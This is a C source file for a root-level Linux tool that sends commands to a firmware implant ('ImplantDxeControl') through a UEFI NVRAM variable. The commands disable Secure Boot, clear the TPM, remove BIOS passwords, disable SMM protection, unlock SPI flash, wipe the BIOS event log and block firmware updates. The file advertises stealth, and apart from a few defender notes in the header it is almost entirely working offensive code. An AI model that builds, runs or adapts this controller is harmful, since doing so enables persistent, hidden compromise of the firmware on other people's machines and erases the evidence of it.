/*
 * NVRAM C2 Client - Remote BIOS Control via UEFI Variables
 * 
 * PURPOSE: Send commands to ImplantDxeControl via NVRAM variables
 * EXECUTION: Linux userspace (requires root/CAP_SYS_ADMIN)
 * PRIVILEGE: Requires efivarfs mounted and writable
 * 
 * CAPABILITIES:
 * 1. Disable Secure Boot remotely
 * 2. Clear TPM configuration
 * 3. Disable BIOS passwords
 * 4. Enable legacy boot modes
 * 5. Query/force SPI unlock status
 * 
 * NVRAM C2 PROTOCOL:
 * Variable: SysBiosCtrl (GUID: {DEADBEEF-1337-4242-1337-DEADBEEF1338})
 * Structure:
 *   Offset 0-3: Magic (0x42494F53 "BIOS")
 *   Offset 4:   Command code
 *   Offset 5-N: Command data (256 bytes)
 * 
 * STEALTH CHARACTERISTICS:
 * - No network traffic (NVRAM only)
 * - Executes during next boot
 * - Leaves minimal forensic evidence
 * - Can be triggered via local/remote shell
 * 
 * DETECTION METHODS (for defenders):
 * - Monitor NVRAM writes to unusual GUIDs
 * - Audit efivar access logs
 * - Scan for suspicious variable names
 * - Integrity check NVRAM contents
 * 
 * MITIGATION (for defenders):
 * - Restrict efivarfs write access
 * - Enable NVRAM write logging
 * - Use authenticated UEFI variables
 * - Monitor boot security setting changes
 * 
 * AUTHOR: Tier-0 Offensive Firmware Research
 * LICENSE: Authorized security testing only
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>

#define EFIVARFS_PATH "/sys/firmware/efi/efivars"
#define VAR_NAME "SysBiosCtrl-deadbeef-1337-4242-1337-deadbeef1338"
#define VAR_PATH EFIVARFS_PATH "/" VAR_NAME

#define BIOS_CMD_MAGIC              0x42494F53
#define BIOS_CMD_DISABLE_SECUREBOOT 0x01
#define BIOS_CMD_CLEAR_TPM          0x02
#define BIOS_CMD_DISABLE_PASSWORD   0x03
#define BIOS_CMD_ENABLE_LEGACY      0x04
#define BIOS_CMD_DISABLE_SMM_PROT   0x05
#define BIOS_CMD_QUERY_SPI_STATUS   0x06
#define BIOS_CMD_FORCE_SPI_UNLOCK   0x07
#define BIOS_CMD_MODIFY_BOOT_ORDER  0x08
#define BIOS_CMD_DISABLE_UEFI_AUTH  0x09
#define BIOS_CMD_ENABLE_TEST_MODE   0x0A
#define BIOS_CMD_CLEAR_EVENT_LOG    0x0B
#define BIOS_CMD_DISABLE_UPDATES    0x0C

#define EFI_VARIABLE_NON_VOLATILE                          0x00000001
#define EFI_VARIABLE_BOOTSERVICE_ACCESS                    0x00000002
#define EFI_VARIABLE_RUNTIME_ACCESS                        0x00000004

#pragma pack(1)
typedef struct {
    uint32_t attributes;
    uint32_t magic;
    uint8_t  command;
    uint8_t  data[256];
} bios_cmd_packet_t;
#pragma pack()

void print_banner() {
    printf("\n");
    printf("╔════════════════════════════════════════════════════════════╗\n");
    printf("║  NVRAM C2 Client - Remote BIOS Control via UEFI Variables ║\n");
    printf("║  Stealthy firmware manipulation without network traffic   ║\n");
    printf("╚════════════════════════════════════════════════════════════╝\n");
    printf("\n");
}

void print_usage(const char *prog) {
    printf("Usage: %s <command> [options]\n\n", prog);
    printf("Commands:\n");
    printf("  disable-secureboot     Disable Secure Boot on next reboot\n");
    printf("  clear-tpm              Clear TPM configuration\n");
    printf("  disable-password       Disable BIOS setup password\n");
    printf("  enable-legacy          Enable legacy boot mode\n");
    printf("  disable-smm-prot       Disable SMM protection\n");
    printf("  query-spi              Query SPI lock status\n");
    printf("  force-spi-unlock       Force SPI unlock (requires SMM cooperation)\n");
    printf("  modify-boot-order      Modify UEFI boot order\n");
    printf("  disable-uefi-auth      Disable UEFI authenticated variables (PK/KEK)\n");
    printf("  enable-test-mode       Enable UEFI test/debug mode\n");
    printf("  clear-event-log        Clear BIOS event log\n");
    printf("  disable-updates        Disable firmware update capability\n");
    printf("  status                 Check if C2 variable exists\n");
    printf("  clear                  Clear C2 variable\n");
    printf("\n");
    printf("Examples:\n");
    printf("  sudo %s disable-secureboot\n", prog);
    printf("  sudo %s query-spi\n", prog);
    printf("  sudo %s clear-tpm\n", prog);
    printf("  sudo %s disable-uefi-auth\n", prog);
    printf("\n");
    printf("Requirements:\n");
    printf("  - Root privileges or CAP_SYS_ADMIN\n");
    printf("  - efivarfs mounted at %s\n", EFIVARFS_PATH);
    printf("  - ImplantDxeControl.efi installed in target firmware\n");
    printf("\n");
}

int check_efivarfs() {
    struct stat st;
    if (stat(EFIVARFS_PATH, &st) != 0) {
        fprintf(stderr, "[!] efivarfs not mounted at %s\n", EFIVARFS_PATH);
        fprintf(stderr, "[*] Mount with: mount -t efivarfs efivarfs %s\n", EFIVARFS_PATH);
        return -1;
    }
    
    if (!S_ISDIR(st.st_mode)) {
        fprintf(stderr, "[!] %s is not a directory\n", EFIVARFS_PATH);
        return -1;
    }
    
    return 0;
}

int send_command(uint8_t cmd_code, const uint8_t *data, size_t data_len) {
    bios_cmd_packet_t packet;
    int fd;
    ssize_t written;
    
    if (data_len > 256) {
        fprintf(stderr, "[!] Data too large (max 256 bytes)\n");
        return -1;
    }
    
    memset(&packet, 0, sizeof(packet));
    
    packet.attributes = EFI_VARIABLE_NON_VOLATILE |
                       EFI_VARIABLE_BOOTSERVICE_ACCESS |
                       EFI_VARIABLE_RUNTIME_ACCESS;
    packet.magic = BIOS_CMD_MAGIC;
    packet.command = cmd_code;
    
    if (data && data_len > 0) {
        memcpy(packet.data, data, data_len);
    }
    
    printf("[*] Creating NVRAM C2 variable: %s\n", VAR_NAME);
    printf("[*] Command code: 0x%02X\n", cmd_code);
    printf("[*] Magic: 0x%08X\n", packet.magic);
    
    unlink(VAR_PATH);
    
    fd = open(VAR_PATH, O_WRONLY | O_CREAT, 0644);
    if (fd < 0) {
        fprintf(stderr, "[!] Failed to create NVRAM variable: %s\n", strerror(errno));
        fprintf(stderr, "[*] Are you running as root?\n");
        return -1;
    }
    
    written = write(fd, &packet, sizeof(packet));
    if (written != sizeof(packet)) {
        fprintf(stderr, "[!] Failed to write NVRAM variable: %s\n", strerror(errno));
        close(fd);
        return -1;
    }
    
    close(fd);
    
    printf("[+] Command sent successfully\n");
    printf("[*] Command will execute on next boot when ImplantDxeControl runs\n");
    printf("[*] Reboot system to activate\n");
    
    return 0;
}

int check_status() {
    struct stat st;
    
    printf("[*] Checking for C2 variable: %s\n", VAR_NAME);
    
    if (stat(VAR_PATH, &st) == 0) {
        printf("[+] C2 variable exists (size: %ld bytes)\n", st.st_size);
        printf("[*] Reading variable contents...\n");
        
        int fd = open(VAR_PATH, O_RDONLY);
        if (fd >= 0) {
            bios_cmd_packet_t packet;
            ssize_t bytes_read = read(fd, &packet, sizeof(packet));
            if (bytes_read > 0) {
                printf("[*] Attributes: 0x%08X\n", packet.attributes);
                printf("[*] Magic: 0x%08X %s\n", packet.magic,
                       packet.magic == BIOS_CMD_MAGIC ? "(VALID)" : "(INVALID)");
                printf("[*] Command: 0x%02X\n", packet.command);
            }
            close(fd);
        }
        return 0;
    } else {
        printf("[-] C2 variable does not exist\n");
        printf("[*] No pending commands\n");
        return 1;
    }
}

int clear_variable() {
    printf("[*] Clearing C2 variable: %s\n", VAR_NAME);
    
    if (unlink(VAR_PATH) == 0) {
        printf("[+] C2 variable cleared\n");
        return 0;
    } else if (errno == ENOENT) {
        printf("[-] C2 variable does not exist\n");
        return 0;
    } else {
        fprintf(stderr, "[!] Failed to clear variable: %s\n", strerror(errno));
        return -1;
    }
}

int main(int argc, char *argv[]) {
    print_banner();
    
    if (geteuid() != 0) {
        fprintf(stderr, "[!] This tool requires root privileges\n");
        fprintf(stderr, "[*] Run with: sudo %s\n", argv[0]);
        return 1;
    }
    
    if (argc < 2) {
        print_usage(argv[0]);
        return 1;
    }
    
    if (check_efivarfs() != 0) {
        return 1;
    }
    
    const char *cmd = argv[1];
    
    if (strcmp(cmd, "disable-secureboot") == 0) {
        printf("[*] Disabling Secure Boot...\n");
        return send_command(BIOS_CMD_DISABLE_SECUREBOOT, NULL, 0);
    }
    else if (strcmp(cmd, "clear-tpm") == 0) {
        printf("[*] Clearing TPM configuration...\n");
        return send_command(BIOS_CMD_CLEAR_TPM, NULL, 0);
    }
    else if (strcmp(cmd, "disable-password") == 0) {
        printf("[*] Disabling BIOS password...\n");
        return send_command(BIOS_CMD_DISABLE_PASSWORD, NULL, 0);
    }
    else if (strcmp(cmd, "enable-legacy") == 0) {
        printf("[*] Enabling legacy boot mode...\n");
        return send_command(BIOS_CMD_ENABLE_LEGACY, NULL, 0);
    }
    else if (strcmp(cmd, "disable-smm-prot") == 0) {
        printf("[*] Disabling SMM protection...\n");
        return send_command(BIOS_CMD_DISABLE_SMM_PROT, NULL, 0);
    }
    else if (strcmp(cmd, "query-spi") == 0) {
        printf("[*] Querying SPI lock status...\n");
        return send_command(BIOS_CMD_QUERY_SPI_STATUS, NULL, 0);
    }
    else if (strcmp(cmd, "force-spi-unlock") == 0) {
        printf("[*] Forcing SPI unlock (requires SMM cooperation)...\n");
        return send_command(BIOS_CMD_FORCE_SPI_UNLOCK, NULL, 0);
    }
    else if (strcmp(cmd, "modify-boot-order") == 0) {
        printf("[*] Modifying UEFI boot order...\n");
        return send_command(BIOS_CMD_MODIFY_BOOT_ORDER, NULL, 0);
    }
    else if (strcmp(cmd, "disable-uefi-auth") == 0) {
        printf("[*] Disabling UEFI authenticated variables (PK/KEK)...\n");
        printf("[!] WARNING: This removes Secure Boot protection\n");
        return send_command(BIOS_CMD_DISABLE_UEFI_AUTH, NULL, 0);
    }
    else if (strcmp(cmd, "enable-test-mode") == 0) {
        printf("[*] Enabling UEFI test/debug mode...\n");
        return send_command(BIOS_CMD_ENABLE_TEST_MODE, NULL, 0);
    }
    else if (strcmp(cmd, "clear-event-log") == 0) {
        printf("[*] Clearing BIOS event log...\n");
        printf("[!] WARNING: This erases security audit trails\n");
        return send_command(BIOS_CMD_CLEAR_EVENT_LOG, NULL, 0);
    }
    else if (strcmp(cmd, "disable-updates") == 0) {
        printf("[*] Disabling firmware update capability...\n");
        printf("[!] WARNING: Prevents legitimate firmware patches\n");
        return send_command(BIOS_CMD_DISABLE_UPDATES, NULL, 0);
    }
    else if (strcmp(cmd, "status") == 0) {
        return check_status();
    }
    else if (strcmp(cmd, "clear") == 0) {
        return clear_variable();
    }
    else {
        fprintf(stderr, "[!] Unknown command: %s\n", cmd);
        print_usage(argv[0]);
        return 1;
    }
    
    return 0;
}
